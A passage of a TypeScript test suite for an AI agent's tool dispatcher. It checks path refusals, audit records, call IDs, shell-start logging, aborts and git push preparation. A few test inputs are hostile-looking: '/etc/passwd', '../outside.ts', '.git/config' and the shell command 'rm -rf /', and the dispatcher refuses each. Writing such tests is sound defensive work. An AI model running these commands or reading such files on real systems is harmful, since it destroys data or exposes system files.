  // A path that the lexical rules refuse, and no path at all, are refused
  // by the dispatcher itself, with the rules' own reason, before the folder
  // resolves and before anything is recorded as an action.
  for (const [of, reason] of [
    [(input: { value: string }) => input.value, "absolute"],
    [() => null, "not_text"],
    [() => "", "empty"],
    [() => "../outside.ts", "dot_dot"],
    [() => ".git/config", "git"],
  ] as const) {
    const probe = actionProbe("write_probe", "path", { of });
    const harness = setup([probe.tool], { decide: allowRepo("repo.write") });
    expect(
      await harness.dispatcher.call(harness.context, "write_probe", {
        value: "/etc/passwd",
      }),
      reason,
    ).toEqual({ ok: false, code: "path_refused", reason });
    // Only the call's record, with its result: no action was about to
    // happen, and the tool never ran.
    expect(harness.records, reason).toEqual([
      callRecord({
        tool: "write_probe",
        capability: "repo.write",
        path: null,
        result: "path_refused",
      }),
    ]);
    expect(probe.runs, reason).toEqual([]);
    expect(harness.resolutions, reason).toEqual([]);
    await settle();
    expect(harness.checker.ends, reason).toBe(1);
  }

  // A shell tool whose reader names no command: refused as well, with one
  // `record_refused` line, so that no shell starts unrecorded.
  const shell = actionProbe("shell_probe", "command", {
    capability: "terminal.execute",
    of: () => null,
  });
  const harness = setup([shell.tool], {
    decide: allowRepo("terminal.execute"),
  });
  expect(
    await harness.dispatcher.call(harness.context, "shell_probe", {
      value: "npm run check",
    }),
  ).toEqual({ ok: false, code: "record_failed" });
  expect(harness.records).toEqual([
    callRecord({
      tool: "shell_probe",
      capability: "terminal.execute",
      path: null,
      result: "record_refused",
    }),
  ]);
  expect(shell.runs).toEqual([]);
  expect(harness.resolutions).toEqual([]);
});

test("a subject reader that failed is not an input that names none: the call is refused and nothing runs", async () => {
  // A reader that throws, and one that gives something that is not text:
  // a third answer of its own, which the dispatcher refuses. Both kinds.
  for (const of of [
    () => {
      throw new Error("no subject");
    },
    () => 7 as unknown as string,
    () => undefined as unknown as string,
    () => ({ path: "src/a.ts" }) as unknown as string,
  ]) {
    for (const kind of ["path", "command"] as const) {
      const capability = kind === "path" ? "repo.write" : "terminal.execute";
      const probe = actionProbe(`probe_${kind}`, kind, { capability, of });
      const harness = setup([probe.tool], { decide: allowRepo(capability) });
      expect(
        await harness.dispatcher.call(harness.context, `probe_${kind}`, {
          value: "src/a.ts",
        }),
        kind,
      ).toEqual({ ok: false, code: "record_failed" });
      // Nothing ran, nothing resolved, no action was recorded, and the
      // attempt left one line of its own.
      expect(probe.runs, kind).toEqual([]);
      expect(harness.resolutions, kind).toEqual([]);
      expect(harness.records, kind).toEqual([
        callRecord({
          tool: `probe_${kind}`,
          capability,
          path: null,
          result: "record_refused",
        }),
      ]);
      await settle();
      expect(harness.checker.ends, kind).toBe(1);
    }
  }

  // The reader that failed is told apart from a reader that gave null: a
  // path subject of null is refused by the path rules (`not_text`), and a
  // reader that failed never reaches them.
  const read = defineTool({
    name: "probe_read",
    capability: "repo.write",
    input: z.strictObject({ value: z.string() }),
    recordSubject: {
      kind: "path",
      of: (input) => {
        if (input.value === "throw") {
          throw new Error("no subject");
        }
        return input.value === "null" ? null : input.value;
      },
    },
    run: async () => ({ ok: true, result: { done: true } }),
  });
  const parsedText = read.parse({ value: "src/a.ts" });
  const parsedNull = read.parse({ value: "null" });
  const parsedThrow = read.parse({ value: "throw" });
  expect(parsedText.ok && parsedText.subject).toEqual({
    ok: true,
    text: "src/a.ts",
  });
  expect(parsedNull.ok && parsedNull.subject).toEqual({ ok: true, text: null });
  expect(parsedThrow.ok && parsedThrow.subject).toEqual({ ok: false });
});

test("a record_refused line is not written when no line can be written: a clock without a valid time leaves nothing", async () => {
  for (const now of [
    () => new Date(Number.NaN),
    () => undefined as unknown as Date,
  ]) {
    const probe = actionProbe("write_probe", "path", {
      of: () => `src/a${String.fromCharCode(0x200b)}.ts`,
    });
    const harness = setup([probe.tool], {
      decide: allowRepo("repo.write"),
      now,
    });
    expect(
      await harness.dispatcher.call(harness.context, "write_probe", {
        value: "src/a.ts",
      }),
    ).toEqual({ ok: false, code: "record_failed" });
    expect(harness.records).toEqual([]);
    expect(probe.runs).toEqual([]);
  }
});

test("an abort after the action's record answers aborted and records it: the record of an action that did not happen is followed by the result of its call", async () => {
  const probe = actionProbe("write_probe", "path");
  const aborting: { controller?: AbortController } = {};
  // A source that makes a new ID on every call, so that a second ID made
  // for the aborted result would show.
  const ids = countingIds();
  const harness = setup([probe.tool], {
    decide: allowRepo("repo.write"),
    record: (entry) => {
      if (entry.kind === "tool_action_started") {
        aborting.controller?.abort();
      }
      return undefined;
    },
    newCallId: ids.next,
  });
  aborting.controller = harness.controller;
  expect(
    await harness.dispatcher.call(harness.context, "write_probe", {
      value: "src/a.ts",
    }),
  ).toEqual({ ok: false, code: "aborted" });
  expect(harness.records).toEqual([
    actionRecord({ callId: idNumber(1) }),
    callRecord({
      callId: idNumber(1),
      tool: "write_probe",
      capability: "repo.write",
      path: null,
      result: "aborted",
    }),
  ]);
  // The aborted result carries the action's ID: one ID, made once.
  const [action, call] = harness.records as [ToolActionRecord, ToolCallRecord];
  expect(call.callId).toBe(action.callId);
  expect(ids.made).toHaveLength(1);
  expect(probe.runs).toEqual([]);
  await settle();
  expect(harness.checker.ends).toBe(1);
});

test("an input that does not parse records no action: nothing is about to happen", async () => {
  const probe = actionProbe("write_probe", "path");
  const harness = setup([probe.tool], { decide: allowRepo("repo.write") });
  expect(
    await harness.dispatcher.call(harness.context, "write_probe", {
      value: 7,
    }),
  ).toEqual({ ok: false, code: "invalid_input" });
  expect(harness.records).toEqual([
    callRecord({
      tool: "write_probe",
      capability: "repo.write",
      path: null,
      result: "invalid_input",
    }),
  ]);
  expect(probe.runs).toEqual([]);
});

test("a tool that declares no subject records nothing before it runs: the read tools declare none", async () => {
  // A tool without a subject: only its answer is recorded.
  const probe = probeTool("probe");
  const plain = setup([probe.tool]);
  expect(
    (await plain.dispatcher.call(plain.context, "probe", { value: "x" })).ok,
  ).toBe(true);
  expect(plain.records).toEqual([callRecord()]);
  expect(plain.records.map((entry) => entry.kind)).toEqual([
    "tool_call_allowed",
  ]);
  expect(probe.tool.subject).toBeNull();

  // The read tools of production declare no subject, so a read is never
  // recorded before it runs. Their file system is never reached here.
  const files = new Proxy(
    {},
    {
      get: () => () => {
        throw new Error("The read tools do not run in this test.");
      },
    },
  ) as Parameters<typeof createReadTools>[0]["files"];
  const readTools = createReadTools({
    files,
    sleep: async () => undefined,
  });
  expect(readTools.map((tool) => tool.name)).toEqual([
    "list_directory",
    "read_file",
  ]);
  expect(readTools.map((tool) => tool.subject)).toEqual([null, null]);
  const reads = setup(readTools);
  const answer = await reads.dispatcher.call(reads.context, "read_file", {
    path: "src/a.ts",
  });
  expect(answer.ok).toBe(false);
  expect(reads.records.map((entry) => entry.kind)).toEqual([
    "tool_call_allowed",
  ]);
});

// The ID of a call (#36, Project Manager decisions of 2026-12-23: a call ID
// links an action to its call, and a shell start to its call too): made by
// the dispatcher once for every call that reaches the check, immediately
// before the check, passed to the check beside the request, and carried by
// the call's `shell_start_allowed` line, which the enforcement point
// writes, its `tool_action_started` line, and its `tool_call_allowed` line.

/** A source of call IDs that counts them: the n-th ID ends in n. */
function countingIds() {
  const made: string[] = [];
  return {
    made,
    next: () => {
      const id = idNumber(made.length + 1);
      made.push(id);
      return id;
    },
  };
}

/** The n-th ID of `countingIds`, a UUID of version 4 in lower case. */
function idNumber(n: number): string {
  return `00000000-0000-4000-8000-${String(n).padStart(12, "0")}`;
}

test("each allowed call gets one ID, made before its check and before anything of it is recorded, and its check, its action's line, and its call's line get the same one", async () => {
  const ids = countingIds();
  // How many records were taken when each ID was made.
  const recordsWhenMade: number[] = [];
  const holder: { harness?: ReturnType<typeof setup> } = {};
  const write = actionProbe("write_probe", "path");
  const read = probeTool("probe");
  // A command whose subject cannot be recorded: the call leaves one
  // `record_refused` line and no action's line.
  const refusing = actionProbe("shell_probe", "command", {
    capability: "terminal.execute",
    of: () => null,
  });
  // A tool whose parse throws: the call leaves one `tool_failed` line.
  const broken: Tool = Object.freeze({
    name: "broken",
    capability: "repo.read",
    subject: null,
    prepares: false,
    parse: () => {
      throw new Error("the parse failed");
    },
  });
  const harness = setup([write.tool, read.tool, refusing.tool, broken], {
    decide: (request) => ({ allowed: true, request }),
    // The last call is aborted once its action is recorded.
    record: (entry) => {
      if (
        entry.kind === "tool_action_started" &&
        entry.subject === "src/abort.ts"
      ) {
        holder.harness?.controller.abort();
      }
      return undefined;
    },
    newCallId: () => {
      recordsWhenMade.push(holder.harness?.records.length ?? -1);
      return ids.next();
    },
  });
  holder.harness = harness;
  let calls = 0;
  const call = (name: string, value: unknown) => {
    calls += 1;
    return harness.dispatcher.call(harness.context, name, { value });
  };
  expect((await call("write_probe", "src/a.ts")).ok).toBe(true);
  expect((await call("probe", "x")).ok).toBe(true);
  expect(await call("shell_probe", "rm -rf /")).toEqual({
    ok: false,
    code: "record_failed",
  });
  expect(await call("write_probe", 7)).toEqual({
    ok: false,
    code: "invalid_input",
  });
  expect(await call("broken", "x")).toEqual({
    ok: false,
    code: "tool_failed",
  });
  expect(await call("write_probe", "../outside.ts")).toMatchObject({
    ok: false,
    code: "path_refused",
  });
  expect(await call("write_probe", "src/b.ts")).toMatchObject({ ok: true });
  expect(await call("write_probe", "src/abort.ts")).toEqual({
    ok: false,
    code: "aborted",
  });

  // One ID for each call, made once, and before the first record of it.
  expect(ids.made).toHaveLength(calls);
  expect(ids.made).toEqual([1, 2, 3, 4, 5, 6, 7, 8].map(idNumber));
  expect(recordsWhenMade).toEqual([0, 2, 3, 4, 5, 6, 7, 9]);
  // Each check got its call's ID, made before it, beside the request.
  expect(harness.checker.callIds).toEqual(ids.made);
  for (const request of harness.checker.requests) {
    expect(Object.keys(request as object).sort()).toEqual([
      "agentId",
      "capability",
      "repositoryId",
    ]);
  }
  const written = { tool: "write_probe", capability: "repo.write" } as const;
  expect(harness.records).toEqual([
    // The action and its call: the same ID.
    actionRecord({ callId: idNumber(1) }),
    callRecord({ ...written, callId: idNumber(1), path: null }),
    // A call that records no action: only its call's line holds the ID.
    callRecord({ callId: idNumber(2), path: "x" }),
    callRecord({
      callId: idNumber(3),
      tool: "shell_probe",
      capability: "terminal.execute",
      path: null,
      result: "record_refused",
    }),
    callRecord({
      ...written,
      callId: idNumber(4),
      path: null,
      result: "invalid_input",
    }),
    callRecord({
      callId: idNumber(5),
      tool: "broken",
      path: null,
      result: "tool_failed",
    }),
    callRecord({
      ...written,
      callId: idNumber(6),
      path: null,
      result: "path_refused",
    }),
    actionRecord({ callId: idNumber(7), subject: "src/b.ts" }),
    callRecord({ ...written, callId: idNumber(7), path: null }),
    // An aborted call: its result carries the ID of its action.
    actionRecord({ callId: idNumber(8), subject: "src/abort.ts" }),
    callRecord({
      ...written,
      callId: idNumber(8),
      path: null,
      result: "aborted",
    }),
  ]);
  // Each call's lines share its one ID, and no two calls share one.
  const recordedIds = harness.records.map(
    (entry) => (entry as ToolActionRecord | ToolCallRecord).callId,
  );
  expect(new Set(recordedIds).size).toBe(calls);
});

test("two calls of the same tool in one run at once get two IDs of the dispatcher's own, and each action's line matches its own call's line by it", async () => {
  const first = deferred<ToolRunOutcome>();
  const second = deferred<ToolRunOutcome>();
  const probe = actionProbe("write_probe", "path", {
    answer: (input) =>
      input.value === "src/a.ts" ? first.promise : second.promise,
  });
  // The dispatcher's own source of IDs, `crypto.randomUUID`.
  const harness = setup([probe.tool], {
    decide: allowRepo("repo.write"),
    newCallId: "dispatcher",
  });
  const a = harness.dispatcher.call(harness.context, "write_probe", {
    value: "src/a.ts",
  });
  const b = harness.dispatcher.call(harness.context, "write_probe", {
    value: "src/b.ts",
  });
  await settle();
  // Both actions are recorded and both tools run before either answers.
  expect(probe.runs).toEqual([{ value: "src/a.ts" }, { value: "src/b.ts" }]);
  // The second call answers first, with a refusal; the first after it.
  second.resolve({ ok: false, code: "not_found" });
  expect(await b).toEqual({ ok: false, code: "not_found" });
  first.resolve({ ok: true, result: { done: true } });
  expect(await a).toMatchObject({ ok: true });

  expect(harness.records.map((entry) => entry.kind)).toEqual([
    "tool_action_started",
    "tool_action_started",
    "tool_call_allowed",
    "tool_call_allowed",
  ]);
  const actions = harness.records.filter(
    (entry): entry is ToolActionRecord => entry.kind === "tool_action_started",
  );
  const calls = harness.records.filter(
    (entry): entry is ToolCallRecord => entry.kind === "tool_call_allowed",
  );
  // The run, the tool, and the time are the same in all four lines, so
  // none of them tells the two calls apart.
  for (const entry of harness.records) {
    expect(entry).toMatchObject({
      tool: "write_probe",
      runId: RUN_ID,
      at: new Date(NOW).toISOString(),
    });
  }
  // Two IDs, one for each call, in the dispatcher's form.
  const ids = actions.map((action) => action.callId);
  for (const id of ids) {
    expect(id).toMatch(TOOL_CALL_ID_PATTERN);
  }
  expect(new Set(ids).size).toBe(2);
  expect(new Set(calls.map((entry) => entry.callId))).toEqual(new Set(ids));
  // Each action's line matches exactly its own call's line: the write of
  // src/a.ts answered ok and the write of src/b.ts not_found, although the
  // calls' lines came in the other order.
  const matched = actions.map((action) => [
    action.subject,
    calls
      .filter((entry) => entry.callId === action.callId)
      .map((entry) => entry.result),
  ]);
  expect(matched).toEqual([
    ["src/a.ts", ["ok"]],
    ["src/b.ts", ["not_found"]],
  ]);
  expect(calls[0]?.callId).toBe(actions[1]?.callId);
});

test("a source of IDs that throws or gives no ID of the dispatcher's form refuses the call with record_failed before its check: nothing is checked, nothing runs, and nothing is recorded", async () => {
  const sources: (() => unknown)[] = [
    () => {
      throw new Error("no randomness");
    },
    () => "",
    () => CALL_ID.toUpperCase(),
    () => `{${CALL_ID}}`,
    () => `${CALL_ID}\n`,
    () => ` ${CALL_ID}`,
    () => CALL_ID.replaceAll("-", ""),
    // A UUID of version 7, as the protocol's IDs are, and one of version 4
    // with another variant.
    () => RUN_ID,
    () => "3f1c2d4e-5a6b-4c7d-ce9f-0a1b2c3d4e5f",
    () => 7,
    () => undefined,
    () => ({ toString: () => CALL_ID }),
  ];
  for (const source of sources) {
    const write = actionProbe("write_probe", "path");
    const read = probeTool("probe");
    const harness = setup([write.tool, read.tool], {
      decide: (request) => ({ allowed: true, request }),
      newCallId: source as () => string,
    });
    for (const name of ["write_probe", "probe"]) {
      expect(
        await harness.dispatcher.call(harness.context, name, {
          value: "src/a.ts",
        }),
        String(source),
      ).toEqual({ ok: false, code: "record_failed" });
    }
    expect(harness.records).toEqual([]);
    expect(harness.resolutions).toEqual([]);
    expect(write.runs).toEqual([]);
    expect(read.runs).toEqual([]);
    // No check was asked, so no action is held and no start was recorded.
    expect(harness.checker.requests).toEqual([]);
    await settle();
    expect(harness.checker.ends).toBe(0);
  }
});

test("a call refused before the check gets no ID, and one refused at the check gets one that no record holds", async () => {
  const probe = probeTool("probe");
  const refusals: NonNullable<Parameters<typeof setup>[1]>[] = [
    { decide: () => ({ allowed: false, reason: "no_grant" }) },
    {
      decide: () => {
        throw new Error("check failed");
      },
    },
    {
      decide: () => ({
        allowed: true,
        request: {
          agentId: AGENT_ID,
          capability: "repo.read",
          repositoryId: OTHER_REPOSITORY_ID,
        },
      }),
    },
  ];
  // A tool of a mutating capability without a fitting subject, which the
  // dispatcher refuses before the check.
  const unfit: Tool = Object.freeze({
    ...probe.tool,
    capability: "repo.write",
  });
  const registry: ToolRegistry = Object.freeze({
    get: (name: unknown) =>
      name === "probe" ? probe.tool : name === "unfit" ? unfit : null,
    names: () => ["probe", "unfit"],
  });
  const ids = countingIds();
  for (const options of refusals) {
    const harness = setup([], { ...options, registry, newCallId: ids.next });
    const before = ids.made.length;
    // Refused at the check: the ID was made and given to the check, and no
    // record holds it.
    await harness.dispatcher.call(harness.context, "probe", { value: "x" });
    expect(ids.made).toHaveLength(before + 1);
    expect(harness.checker.callIds).toEqual([ids.made.at(-1)]);
    // Refused before the check: no ID.
    await harness.dispatcher.call(harness.context, "missing", { value: "x" });
    await harness.dispatcher.call(harness.context, "unfit", { value: "x" });
    harness.controller.abort();
    await harness.dispatcher.call(harness.context, "probe", { value: "x" });
    expect(ids.made).toHaveLength(before + 1);
    expect(harness.checker.requests).toHaveLength(1);
    expect(harness.records).toEqual([]);
  }
  expect(probe.runs).toEqual([]);
});

test("through the enforcement point, a shell start's line holds the ID of its call, as its action's line and its call's line do, and a denial holds none", async () => {
  const shell = actionProbe("shell_probe", "command", {
    capability: "terminal.execute",
  });
  const harness = realSetup([grant("terminal.execute")], [shell.tool]);
  for (const command of ["npm test", "npm run build"]) {
    expect(
      await harness.dispatcher.call(harness.context, "shell_probe", {
        value: command,
      }),
    ).toMatchObject({ ok: true });
  }
  expect(harness.recorded.map((entry) => entry.kind)).toEqual([
    "shell_start_allowed",
    "tool_action_started",
    "tool_call_allowed",
    "shell_start_allowed",
    "tool_action_started",
    "tool_call_allowed",
  ]);
  const ids = harness.recorded.map(
    (entry) => (entry as { callId?: unknown }).callId,
  );
  const [first, second] = [ids[0], ids[3]];
  expect(first).toMatch(TOOL_CALL_ID_PATTERN);
  expect(second).toMatch(TOOL_CALL_ID_PATTERN);
  expect(first).not.toBe(second);
  expect(ids).toEqual([first, first, first, second, second, second]);
  expect(harness.recorded[0]).toEqual({
    kind: "shell_start_allowed",
    callId: first,
    runId: RUN_ID,
    agentId: AGENT_ID,
    repositoryId: REPOSITORY_ID,
    at: new Date(NOW).toISOString(),
  });

  // Without the grant, the call is denied: its denial holds no ID, and
  // nothing else is recorded.
  const denied = realSetup([], [shell.tool]);
  expect(
    await denied.dispatcher.call(denied.context, "shell_probe", {
      value: "npm test",
    }),
  ).toEqual({ ok: false, code: "denied", reason: "no_grant" });
  expect(denied.recorded).toEqual([
    {
      kind: "denied",
      reason: "no_grant",
      capability: "terminal.execute",
      runId: RUN_ID,
      agentId: AGENT_ID,
      repositoryId: REPOSITORY_ID,
      providerConnectionId: PROVIDER_CONNECTION_ID,
      at: new Date(NOW).toISOString(),
    },
  ]);
  expect(shell.runs).toEqual([
    { value: "npm test" },
    { value: "npm run build" },
  ]);
});

// A tool that prepares its action before the action is recorded: a push,
// whose record holds the remote and the ref that it pushes to (#36, Project
// Manager decision of 2026-12-23).

/** What `preparedProbe` prepares unless a test gives another. */
const DESTINATION = Object.freeze({
  remote: "origin",
  ref: "refs/heads/main",
});

/** What `preparedProbe` prepares: the destination, and a note of its own. */
interface ProbePrepared extends ToolPrepared {
  readonly note: string;
}

/**
 * A test tool of `git.push` that prepares its action, as the push does: its
 * preparation notes the context it ran in and answers what the test sets,
 * and its run notes what it got.
 */
function preparedProbe(
  name: string,
  options: {
    readonly prepare?: (
      context: ToolRunContext,
    ) => Promise<ProbePrepared | ToolRunFailure>;
    readonly events?: string[];
  } = {},
) {
  const preparations: ToolRunContext[] = [];
  const prepared: (ProbePrepared | ToolRunFailure)[] = [];
  const runs: {
    readonly context: ToolRunContext;
    readonly prepared: ProbePrepared;
  }[] = [];
  const tool = defineTool({
    name,
    capability: "git.push",
    input: z.strictObject({ value: z.string() }),
    recordSubject: { kind: "path", of: () => "." },
    prepare: async (_input, context) => {
      options.events?.push("prepare");
      preparations.push(context);
      const outcome: ProbePrepared | ToolRunFailure =
        options.prepare === undefined
          ? { ok: true, destination: DESTINATION, note: "prepared" }
          : await options.prepare(context);
      prepared.push(outcome);
      return outcome;
    },
    run: async (_input, context, given) => {
      options.events?.push("run");
      runs.push({ context, prepared: given });
      return { ok: true, result: { pushed: given.destination.ref } };
    },
  });
  return { tool, preparations, prepared, runs };
}

/** The record of an action of `preparedProbe`, with `fields` changed. */
function pushRecord(fields: Partial<ToolActionRecord> = {}): ToolActionRecord {
  return actionRecord({
    tool: "push_probe",
    capability: "git.push",
    subject: ".",
    destination: DESTINATION,
    ...fields,
  });
}

/** The record of a call of `preparedProbe`, with `fields` changed. */
function pushCallRecord(fields: Partial<ToolCallRecord> = {}): ToolCallRecord {
  return callRecord({
    tool: "push_probe",
    capability: "git.push",
    path: null,
    ...fields,
  });
}

test("a tool that prepares its action resolves its folder and its destination before the record, which holds the destination, and runs in that folder with the very values prepared", async () => {
  const events: string[] = [];
  const probe = preparedProbe("push_probe", { events });
  const write = actionProbe("write_probe", "path", {
    answer: async () => {
      events.push("run");
      return { ok: true, result: { done: true } };
    },
  });
  const harness = setup([probe.tool, write.tool], {
    decide: (request) => ({ allowed: true, request }),
    resolve: async (repositoryId) => {
      events.push("resolve");
      return { ok: true, repositoryId, folder: FOLDER, identity: IDENTITY };
    },
    record: (entry) => {
      events.push(entry.kind);
      return undefined;
    },
  });
  expect(
    await harness.dispatcher.call(harness.context, "push_probe", {
      value: "x",
    }),
  ).toEqual({
    ok: true,
    tool: "push_probe",
    result: { pushed: "refs/heads/main" },
  });
  // The folder resolves once, before the record, and the preparation runs
  // in it; the action runs after the record.
  expect(events).toEqual([
    "resolve",
    "prepare",
    "tool_action_started",
    "run",
    "tool_call_allowed",
  ]);
  expect(harness.resolutions).toEqual([REPOSITORY_ID]);
  expect(harness.records).toEqual([
    pushRecord(),
    pushCallRecord({ result: "ok" }),
  ]);
  // The run got a frozen copy of what the preparation gave, whose
  // destination is the one recorded, in the folder that the preparation ran
  // in.
  const given = probe.prepared[0];
  const ran = probe.runs[0]?.prepared;
  expect(probe.runs).toHaveLength(1);
  expect(ran).toEqual(given);
  expect(ran).not.toBe(given);
  expect(Object.isFrozen(ran)).toBe(true);
  expect(Object.isFrozen(ran?.destination)).toBe(true);
  expect(ran?.destination).toEqual(
    (harness.records[0] as ToolActionRecord).destination,
  );
  expect(probe.runs[0]?.context).toBe(probe.preparations[0]);
  expect(probe.runs[0]?.context).toMatchObject({
    folder: FOLDER,
    folderIdentity: IDENTITY,
  });
  await settle();
  expect(harness.checker.ends).toBe(1);

  // A tool without a preparation is recorded before its folder resolves, as
  // before, and its record names no destination.
  events.length = 0;
  expect(
    await harness.dispatcher.call(harness.context, "write_probe", {
      value: "src/a.ts",
    }),
  ).toEqual({ ok: true, tool: "write_probe", result: { done: true } });
  expect(events).toEqual([
    "tool_action_started",
    "resolve",
    "run",
    "tool_call_allowed",
  ]);
  const written = harness.records[2] as ToolActionRecord;
  expect(written).toEqual(actionRecord());
  expect(Object.keys(written)).not.toContain("destination");
  await settle();
  expect(harness.checker.ends).toBe(2);
});

test("a push's ID is made once, immediately before its check, which gets it, and the push's action's line holds that ID beside its destination, as its call's line does; a source of IDs that fails refuses a push before its check, with nothing checked, resolved, prepared, recorded, or run", async () => {
  const events: string[] = [];
  const ids = countingIds();
  const probe = preparedProbe("push_probe", { events });
  const harness = setup([probe.tool], {
    decide: (request) => {
      events.push("check");
      return { allowed: true, request };
    },
    resolve: async (repositoryId) => {
      events.push("resolve");
      return { ok: true, repositoryId, folder: FOLDER, identity: IDENTITY };
    },
    record: (entry) => {
      events.push(entry.kind);
      return undefined;
    },
    newCallId: () => {
      events.push("id");
      return ids.next();
    },
  });
  const push = () =>
    harness.dispatcher.call(harness.context, "push_probe", { value: "x" });
  const pushed = {
    ok: true,
    tool: "push_probe",
    result: { pushed: "refs/heads/main" },
  };
  expect(await push()).toEqual(pushed);
  expect(await push()).toEqual(pushed);
  // Each push's ID is made immediately before its check, and so before its
  // folder resolves, before its preparation runs, and before anything of it
  // is recorded.
  const steps = [
    "id",
    "check",
    "resolve",
    "prepare",
    "tool_action_started",
    "run",
    "tool_call_allowed",
  ];
  expect(events).toEqual([...steps, ...steps]);
  expect(ids.made).toEqual([idNumber(1), idNumber(2)]);
  expect(harness.checker.callIds).toEqual(ids.made);
  // The action's line of each push holds its call's ID beside its
  // destination, and its call's line holds the same ID.
  expect(harness.records).toEqual([
    pushRecord({ callId: idNumber(1) }),
    pushCallRecord({ callId: idNumber(1), result: "ok" }),
    pushRecord({ callId: idNumber(2) }),
    pushCallRecord({ callId: idNumber(2), result: "ok" }),
  ]);

  // Without an ID, the push is refused before its check: its folder is not
  // resolved, its upstream is not read, and nothing is recorded.
  const failing = preparedProbe("push_probe");
  const refused = setup([failing.tool], {
    decide: allowRepo("git.push"),
    newCallId: () => {
      throw new Error("no randomness");
    },
  });
  expect(
    await refused.dispatcher.call(refused.context, "push_probe", {
      value: "x",
    }),
  ).toEqual({ ok: false, code: "record_failed" });
  expect(refused.checker.requests).toEqual([]);
  expect(refused.resolutions).toEqual([]);
  expect(failing.preparations).toEqual([]);
  expect(failing.runs).toEqual([]);
  expect(refused.records).toEqual([]);
  await settle();
  expect(refused.checker.ends).toBe(0);
});

test("a refusal of the preparation answers the call with its reason and is the call's recorded result: no action's record, and nothing runs", async () => {
  const probe = preparedProbe("push_probe", {
    prepare: async () => ({
      ok: false,
      code: "git_failed",
      reason: "no_upstream",
    }),
  });
  const harness = setup([probe.tool], { decide: allowRepo("git.push") });
  expect(
    await harness.dispatcher.call(harness.context, "push_probe", {
      value: "x",
    }),
  ).toEqual({ ok: false, code: "git_failed", reason: "no_upstream" });
  expect(harness.records).toEqual([pushCallRecord({ result: "git_failed" })]);
  expect(probe.preparations).toHaveLength(1);
  expect(probe.runs).toEqual([]);
  expect(harness.checker.ends).toBe(1);
});

test("a preparation that fails, or gives anything but its own refusal or a destination of two texts, refuses the call with tool_failed: no action's record, and nothing runs", async () => {
  const outcomes: (() => Promise<unknown>)[] = [
    () => Promise.reject(new Error(FOLDER)),
    () => {
      throw new Error(FOLDER);
    },
    async () => null,
    async () => 7,
    async () => ({ ok: true }),
    async () => ({ ok: true, destination: null }),
    async () => ({ ok: true, destination: "origin refs/heads/main" }),
    async () => ({
      ok: true,
      destination: { remote: 7, ref: "refs/heads/main" },
    }),
    async () => ({ ok: true, destination: { remote: "origin" } }),
    async () => ({
      ok: true,
      get destination(): unknown {
        throw new Error(FOLDER);
      },
    }),
    // A code that no tool answers.
    async () => ({ ok: false, code: "record_failed" }),
    async () => ({ ok: false, code: "denied", reason: "no_grant" }),
    // Only `ok: true` prepares an action.
    async () => ({ ok: 1, destination: DESTINATION }),
    async () => ({ ok: "true", destination: DESTINATION }),
  ];
  for (const [index, outcome] of outcomes.entries()) {
    const probe = preparedProbe("push_probe", {
      prepare: outcome as () => Promise<ProbePrepared>,
    });
    const harness = setup([probe.tool], { decide: allowRepo("git.push") });
    expect(
      await harness.dispatcher.call(harness.context, "push_probe", {
        value: "x",
      }),
      String(index),
    ).toEqual({ ok: false, code: "tool_failed" });
    expect(harness.records, String(index)).toEqual([
      pushCallRecord({ result: "tool_failed" }),
    ]);
    expect(probe.runs, String(index)).toEqual([]);
    await settle();
    expect(harness.checker.ends, String(index)).toBe(1);
  }

  // A hand-built tool whose preparation gives no run of its own: the
  // dispatcher holds what a preparation gives to the same rule.
  const handBuilt: Tool = Object.freeze({
    name: "push_probe",
    capability: "git.push",
    subject: "path",
    prepares: true,
    parse: () =>
      Object.freeze({
        ok: true,
        path: null,
        subject: Object.freeze({ ok: true, text: "." }),
        prepare: async () =>
          ({ ok: true, destination: DESTINATION, run: "push" }) as never,
        run: async () => ({ ok: true, result: null }) as const,
      } as const),
  });
  const harness = setup([handBuilt], { decide: allowRepo("git.push") });
  expect(
    await harness.dispatcher.call(harness.context, "push_probe", {
      value: "x",
    }),
  ).toEqual({ ok: false, code: "tool_failed" });
  expect(harness.records).toEqual([pushCallRecord({ result: "tool_failed" })]);
  expect(harness.checker.ends).toBe(1);
});

test("an abort while the action is prepared answers aborted at once, recorded as the call's result with no action's record; the held action ends once the preparation settled, and nothing runs", async () => {
  const pending = deferred<ProbePrepared | ToolRunFailure>();
  const probe = preparedProbe("push_probe", { prepare: () => pending.promise });
  const harness = setup([probe.tool], { decide: allowRepo("git.push") });
  const answer = harness.dispatcher.call(harness.context, "push_probe", {
    value: "x",
  });
  await settle();
  expect(probe.preparations).toHaveLength(1);
  harness.controller.abort();
  expect(await answer).toEqual({ ok: false, code: "aborted" });
  expect(harness.records).toEqual([pushCallRecord({ result: "aborted" })]);
  // The preparation still runs Git, so the action stays held until it
  // settled.
  expect(harness.checker.ends).toBe(0);
  pending.resolve({ ok: true, destination: DESTINATION, note: "late" });
  await settle();
  expect(harness.checker.ends).toBe(1);
  // Its late answer runs nothing and records nothing.
  expect(probe.runs).toEqual([]);
  expect(harness.records).toHaveLength(1);

  // An abort that comes as the preparation answers, once it settled and
  // before the record: no action's record, and nothing runs. A hand-built
  // tool's preparation gives the dispatcher a remote's name that aborts the
  // run as the dispatcher reads it; `defineTool` refuses such a getter
  // (below).
  const aborting: { controller?: AbortController } = {};
  const lateRuns: string[] = [];
  const late: Tool = Object.freeze({
    name: "push_probe",
    capability: "git.push",
    subject: "path",
    prepares: true,
    parse: () =>
      Object.freeze({
        ok: true,
        path: null,
        subject: Object.freeze({ ok: true, text: "." }),
        prepare: async () =>
          ({
            ok: true,
            destination: {
              get remote(): string {
                aborting.controller?.abort();
                return "origin";
              },
              ref: "refs/heads/main",
            },
            run: async () => {
              lateRuns.push("run");
              return { ok: true, result: null };
            },
          }) as never,
        run: async () => ({ ok: true, result: null }) as const,
      } as const),
  });
  const racing = setup([late], { decide: allowRepo("git.push") });
  aborting.controller = racing.controller;
  expect(
    await racing.dispatcher.call(racing.context, "push_probe", {
      value: "x",
    }),
  ).toEqual({ ok: false, code: "aborted" });
  expect(racing.records).toEqual([pushCallRecord({ result: "aborted" })]);
  expect(lateRuns).toEqual([]);
  expect(racing.checker.ends).toBe(1);
});

test("an abort while a prepared action is recorded answers aborted, and the action never starts: its record is followed by the result of its call", async () => {
  const probe = preparedProbe("push_probe");
  const aborting: { controller?: AbortController } = {};
  const harness = setup([probe.tool], {
    decide: allowRepo("git.push"),
    record: (entry) => {
      if (entry.kind === "tool_action_started") {
        aborting.controller?.abort();
      }
      return undefined;
    },
  });
  aborting.controller = harness.controller;
  expect(
    await harness.dispatcher.call(harness.context, "push_probe", {
      value: "x",
    }),
  ).toEqual({ ok: false, code: "aborted" });
